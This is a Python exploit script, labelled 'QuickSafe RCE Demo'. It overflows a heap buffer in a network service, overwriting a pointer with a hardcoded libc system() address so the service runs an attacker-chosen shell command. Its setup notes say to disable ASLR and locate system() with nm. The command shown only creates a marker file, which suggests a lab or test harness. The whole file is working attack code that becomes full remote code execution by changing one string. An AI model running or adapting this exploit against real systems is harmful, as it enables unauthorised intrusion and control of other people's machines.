#!/usr/bin/env python3
"""
QuickSafe RCE Demo - Attack Script
Exploits heap buffer overflow to redirect execution to libc system().

Prerequisites:
  1. Turn off ASLR: echo 0 | sudo tee /proc/sys/kernel/randomize_va_space
  2. Find system() address in libc:
     nm -D /lib/aarch64-linux-gnu/libc.so.6 | grep -w system
     (or check /lib/x86_64-linux-gnu/libc.so.6 on x86_64)
  3. Set SYSTEM_ADDR below to the address found in step 2.
"""

import os
import socket
import struct
import sys
import time
from datetime import datetime

# 1. 字符串格式：日期 + 时间戳
now = datetime.now()
date_str = now.strftime("%Y-%m-%d")
timestamp = int(now.timestamp())
result_str = f"{date_str}_{timestamp}"

SYSTEM_ADDR = 0xfffff7dfbad0

BUFFER_SIZE = 256
MARKER_NAME = "payload_created.txt" + result_str


def read_server_info(path):
    info = {}
    with open(path, "r", encoding="ascii") as f:
        for line in f:
            key, sep, value = line.strip().partition("=")
            if sep:
                info[key] = value
    host = info.get("HOST", "127.0.0.1")
    port = int(info.get("PORT", "0"), 10)
    if not host or port == 0:
        raise ValueError(f"invalid server.info: {info}")
    return host, port


def main(argv):
    if len(argv) != 3:
        print(f"usage: {argv[0]} <server.info> <run-dir>", file=sys.stderr)
        return 2

    if SYSTEM_ADDR == 0:
        print("[!] SYSTEM_ADDR is not set.", file=sys.stderr)
        print("    Turn off ASLR and find system() address in libc:", file=sys.stderr)
        print("    $ nm -D /lib/aarch64-linux-gnu/libc.so.6 | grep -w system",
              file=sys.stderr)
        print("    Then edit rce_payload.py and set SYSTEM_ADDR.", file=sys.stderr)
        return 1

    host, port = read_server_info(argv[1])
    run_dir = argv[2]
    marker = os.path.join(run_dir, MARKER_NAME)
    cmd = f"touch {marker}"

    payload = bytearray(BUFFER_SIZE + 8)
    cmd_bytes = cmd.encode() + b"\x00"
    if len(cmd_bytes) > BUFFER_SIZE:
        raise ValueError(f"command too long: {len(cmd_bytes)} > {BUFFER_SIZE}")
    payload[:len(cmd_bytes)] = cmd_bytes
    struct.pack_into("<Q", payload, BUFFER_SIZE, SYSTEM_ADDR)

    with socket.create_connection((host, port), timeout=5.0) as sock:
        sock.sendall(bytes(payload))

    print(
        f"[attack] sent {len(payload)} bytes to {host}:{port}"
        f"  system=0x{SYSTEM_ADDR:x}  cmd={cmd}"
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
